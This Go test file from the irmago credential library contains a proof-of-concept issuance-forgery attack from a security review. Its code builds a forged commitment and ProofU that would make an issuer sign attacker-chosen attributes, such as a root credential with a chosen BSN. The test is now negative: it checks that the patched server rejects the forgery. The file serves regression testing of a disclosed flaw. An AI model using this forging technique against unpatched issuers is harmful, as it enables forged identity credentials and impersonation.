package irma

// Unit proof-of-concept test for finding B of the irmago security review of 2026-12-11
// (irmago-security-review-2026-12-11.md, section 3.B): issuance forgery through
// unrestricted ProofU.MUserResponses indices.
//
// During issuance the wallet sends a commitment U and a ProofU showing knowledge of how U
// is built. The verifier multiplies R_i^response into the reconstructed commitment for
// every index i in the client-supplied MUserResponses map, which is meant for
// random-blind attributes only, but whose keys are not restricted. A malicious wallet
// therefore builds U = S^{v'} · R_0^{s} · ∏_k R_k^{x_k} for arbitrary non-blind indices k
// (including the metadata attribute), with matching entries x_k in MUserResponses. The
// issuer signs U·∏R_j^{m_j} with the requested values m_j, so the resulting credential is
// valid over m_k + x_k: attacker-chosen values, of any credential type of the issuer,
// carrying a genuine issuer signature that survives a fix for finding A.
//
// Evidence steps of the report:
//   - step 1 (control): honest issuance of the requested fullName credential verifies and
//     contains the requested values;
//   - step 2 (attack): the malicious commitment and ProofU used to pass the server's
//     verification (handlePostCommitments) and the honest issuer signed it; the resulting
//     credential was a root credential with BSN = 999999990, although the requestor only
//     requested a fullName issuance.
//
// Finding A is covered in zz_poc_forge_test.go. The fix from the report's remediation
// plan has been implemented (keys(MUserResponses) must equal exactly the credential
// type's random-blind indices, enforced by the issuance commitment verification), so
// this is now a negative test: the forged commitment is expected to be rejected.

import (
	"crypto/rand"
	"testing"
	"time"

	"github.com/privacybydesign/gabi"
	"github.com/privacybydesign/gabi/big"
	"github.com/privacybydesign/gabi/gabikeys"
	"github.com/stretchr/testify/require"
)

// zzForgeIssuanceBuilder is the malicious wallet's counterpart of gabi's
// CredentialBuilder: it builds U with R_i^{x_i} terms for arbitrary attribute indices and
// a matching ProofU. It implements gabi.ProofBuilder so that the challenge is computed
// exactly as honest wallets compute it.
type zzForgeIssuanceBuilder struct {
	pk           *gabikeys.PublicKey
	secret       *big.Int
	vPrime       *big.Int
	vPrimeCommit *big.Int
	u            *big.Int
	skRandomizer *big.Int
	mUser        map[int]*big.Int // attacker-chosen x_k, by credential attribute index
	mUserCommit  map[int]*big.Int
}

func zzPocNewForgeIssuanceBuilder(t *testing.T, pk *gabikeys.PublicKey, secret *big.Int, mUser map[int]*big.Int) *zzForgeIssuanceBuilder {
	randBits := func(bitlen uint) *big.Int {
		i, err := big.RandInt(rand.Reader, new(big.Int).Lsh(big.NewInt(1), bitlen))
		require.NoError(t, err)
		return i
	}
	mUserCommit := make(map[int]*big.Int, len(mUser))
	for i := range mUser {
		mUserCommit[i] = randBits(pk.Params.LmCommit)
	}
	vPrime := randBits(pk.Params.LvPrime)
	u := new(big.Int).Exp(pk.S, vPrime, pk.N)
	u.Mul(u, new(big.Int).Exp(pk.R[0], secret, pk.N))
	for i, x := range mUser {
		base := new(big.Int).Exp(pk.R[i], new(big.Int).Abs(x), pk.N)
		if x.Sign() < 0 {
			base.ModInverse(base, pk.N)
		}
		u.Mul(u, base)
	}
	return &zzForgeIssuanceBuilder{
		pk: pk, secret: secret, vPrime: vPrime,
		vPrimeCommit: randBits(pk.Params.LvPrimeCommit), u: u.Mod(u, pk.N),
		mUser: mUser, mUserCommit: mUserCommit,
	}
}

func (b *zzForgeIssuanceBuilder) Commit(randomizers map[string]*big.Int) ([]*big.Int, error) {
	b.skRandomizer = randomizers["secretkey"]
	uCommit := new(big.Int).Exp(b.pk.S, b.vPrimeCommit, b.pk.N)
	uCommit.Mul(uCommit, new(big.Int).Exp(b.pk.R[0], b.skRandomizer, b.pk.N)).Mod(uCommit, b.pk.N)
	for i, commit := range b.mUserCommit {
		uCommit.Mul(uCommit, new(big.Int).Exp(b.pk.R[i], commit, b.pk.N)).Mod(uCommit, b.pk.N)
	}
	return []*big.Int{b.u, uCommit}, nil
}

func (b *zzForgeIssuanceBuilder) CreateProof(challenge *big.Int) gabi.Proof {
	mUserResponses := make(map[int]*big.Int, len(b.mUser))
	for i, x := range b.mUser {
		mUserResponses[i] = new(big.Int).Add(b.mUserCommit[i], new(big.Int).Mul(challenge, x))
	}
	return &gabi.ProofU{
		U:              b.u,
		C:              challenge,
		VPrimeResponse: new(big.Int).Add(b.vPrimeCommit, new(big.Int).Mul(challenge, b.vPrime)),
		SResponse:      new(big.Int).Add(b.skRandomizer, new(big.Int).Mul(challenge, b.secret)),
		MUserResponses: mUserResponses,
	}
}

func (b *zzForgeIssuanceBuilder) PublicKey() *gabikeys.PublicKey             { return b.pk }
func (b *zzForgeIssuanceBuilder) SetProofPCommitment(*gabi.ProofPCommitment) {}

// zzPocVerifyCommitments performs the server's verification of the client's issuance
// commitments (handlePostCommitments) and returns the resulting proof status, without
// requiring the proofs to be valid.
func zzPocVerifyCommitments(
	t *testing.T, conf *Configuration, request *IssuanceRequest,
	commitments *IssueCommitmentMessage, pubkeys []*gabikeys.PublicKey,
) ([][]*DisclosedAttribute, ProofStatus) {
	now := time.Now()
	attrs, status, err := commitments.Disclosure().VerifyAgainstRequest(
		conf, request, request.GetContext(), request.GetNonce(nil), pubkeys, &now, false,
	)
	require.NoError(t, err)
	return attrs, status
}

// The server-side part of an issuance session (irmaserver handlePostCommitments): verify
// the client's commitments, then sign the commitment with the requested attribute values.
func zzPocIssuerSignCommitments(
	t *testing.T, conf *Configuration, issuer *gabi.Issuer, request *IssuanceRequest,
	commitments *IssueCommitmentMessage, pubkeys []*gabikeys.PublicKey, attrs []*big.Int, nonce2 *big.Int,
) *gabi.IssueSignatureMessage {
	_, status := zzPocVerifyCommitments(t, conf, request, commitments, pubkeys)
	require.Equal(t, ProofStatusValid, status)
	signed, err := issuer.IssueSignature(commitments.U, attrs, nil, nonce2, nil)
	require.NoError(t, err)
	return signed
}

func TestZZPocBIssuanceForgery(t *testing.T) {
	conf := parseConfiguration(t)
	issuerid := NewIssuerIdentifier("irma-demo.MijnOverheid")
	fullName := NewCredentialTypeIdentifier("irma-demo.MijnOverheid.fullName")
	sk, pk := zzPocIssuerKeys(t, conf, issuerid)

	// The requestor only asks for issuance of a fullName credential; this is the only
	// credential type it is authorized to have issued.
	request := NewIssuanceRequest([]*CredentialRequest{{
		CredentialTypeID: fullName,
		Attributes:       map[string]string{"firstnames": "John", "firstname": "John", "familyname": "Doe"},
	}})
	request.Context = zzPocContext
	request.Nonce = zzPocNonce
	attrs, err := request.Credentials[0].AttributeList(conf, 0x03, nil, time.Now())
	require.NoError(t, err)

	secret, err := gabi.GenerateSecretAttribute()
	require.NoError(t, err)
	nonce2, err := gabi.GenerateNonce()
	require.NoError(t, err)
	issuer := gabi.NewIssuer(sk, pk, request.GetContext())
	pubkeys := []*gabikeys.PublicKey{pk}

	// Step 1 (control): honest issuance. The credential contains the requested values.
	builder, err := gabi.NewCredentialBuilder(pk, request.GetContext(), secret, nonce2, nil, nil)
	require.NoError(t, err)
	msg, err := builder.CommitToSecretAndProve(request.GetNonce(nil))
	require.NoError(t, err)
	signed := zzPocIssuerSignCommitments(t, conf, issuer, request,
		&IssueCommitmentMessage{IssueCommitmentMessage: msg}, pubkeys, attrs.Ints, nonce2)
	honestCred, err := builder.ConstructCredential(signed, attrs.Ints)
	require.NoError(t, err)
	require.Equal(t, attrs.Ints[0], honestCred.Attributes[1]) // honest fullName metadata
	require.Equal(t, zzPocEncodeAttributeValue("Doe"), honestCred.Attributes[4])

	// Step 2 (attack): the malicious wallet adds R_k^{x_k} terms to U for the metadata
	// attribute and the non-blind attributes, with matching MUserResponses entries. The
	// fullName issuance would effectively become a root issuance with a chosen BSN.
	issuedAt := time.Now() // the attacker knows the issuance date to the week, as does the wallet
	metaRoot := zzPocMetadataAttribute("irma-demo.MijnOverheid.root", sk.Counter, issuedAt)
	mUser := map[int]*big.Int{ // credential attribute indices: 1 = metadata, 2 = firstnames,
		1: new(big.Int).Sub(metaRoot, attrs.Ints[0]), // 3 = firstname, 4 = familyname
		2: new(big.Int).Sub(zzPocEncodeAttributeValue("999999990"), attrs.Ints[1]),
		3: new(big.Int).Neg(attrs.Ints[2]),
		4: new(big.Int).Neg(attrs.Ints[3]),
	}
	forgeBuilder := zzPocNewForgeIssuanceBuilder(t, pk, secret, mUser)
	challenge, err := gabi.ProofBuilderList{forgeBuilder}.Challenge(
		request.GetContext(), request.GetNonce(nil), false)
	require.NoError(t, err)
	proofU := forgeBuilder.CreateProof(challenge).(*gabi.ProofU)

	// The forged ProofU is cryptographically valid on its own: the issuance verification's
	// blind-set check is what must reject it, as the requested credential type has no
	// random blind attributes while the user responses occur at four other indices.
	require.True(t, proofU.Verify(pk, request.GetContext(), request.GetNonce(nil)))
	forgedCommitments := &IssueCommitmentMessage{IssueCommitmentMessage: &gabi.IssueCommitmentMessage{
		U: proofU.U, Proofs: gabi.ProofList{proofU}, Nonce2: nonce2,
	}}
	disclosed, status := zzPocVerifyCommitments(t, conf, request, forgedCommitments, pubkeys)
	require.Empty(t, disclosed)
	require.Equal(t, ProofStatusInvalid, status)
	t.Logf("[BLOCKED] server rejected the forged issuance commitment: user responses at non-blind indices")
}

// TestZZPocBHonestBlindIssuanceAccepted is the honest counterpart of the attack above:
// an issuance commitment for a credential type with a random blind attribute, built by an
// honest wallet that passes the credential type's random blind attribute indices to the
// credential builder (as irmaclient does), must still be accepted by the blind-set-aware
// issuance verification.
func TestZZPocBHonestBlindIssuanceAccepted(t *testing.T) {
	conf := parseConfiguration(t)
	stempas := NewCredentialTypeIdentifier("irma-demo.stemmen.stempas")
	_, pk := zzPocIssuerKeys(t, conf, stempas.IssuerIdentifier())

	request := NewIssuanceRequest([]*CredentialRequest{{
		CredentialTypeID: stempas,
		Attributes:       map[string]string{"election": "t"},
	}})
	request.Context = zzPocContext
	request.Nonce = zzPocNonce

	secret, err := gabi.GenerateSecretAttribute()
	require.NoError(t, err)
	nonce2, err := gabi.GenerateNonce()
	require.NoError(t, err)

	// The wallet commits to its secret and its user share of the random blind attribute
	// (votingnumber), at exactly the credential type's random blind attribute indices.
	rb := conf.Snapshot().CredentialTypes[stempas].RandomBlindAttributeIndices()
	require.Equal(t, []int{2}, rb) // credential attribute indices: 1 = metadata, 2 = election, 3 = votingnumber
	builder, err := gabi.NewCredentialBuilder(pk, request.GetContext(), secret, nonce2, nil, rb)
	require.NoError(t, err)
	msg, err := builder.CommitToSecretAndProve(request.GetNonce(nil))
	require.NoError(t, err)

	// The server's verification accepts the honest commitment, including its user
	// response at the votingnumber index.
	attrs, status := zzPocVerifyCommitments(t, conf, request,
		&IssueCommitmentMessage{IssueCommitmentMessage: msg}, []*gabikeys.PublicKey{pk})
	require.Empty(t, attrs)
	require.Equal(t, ProofStatusValid, status)
}
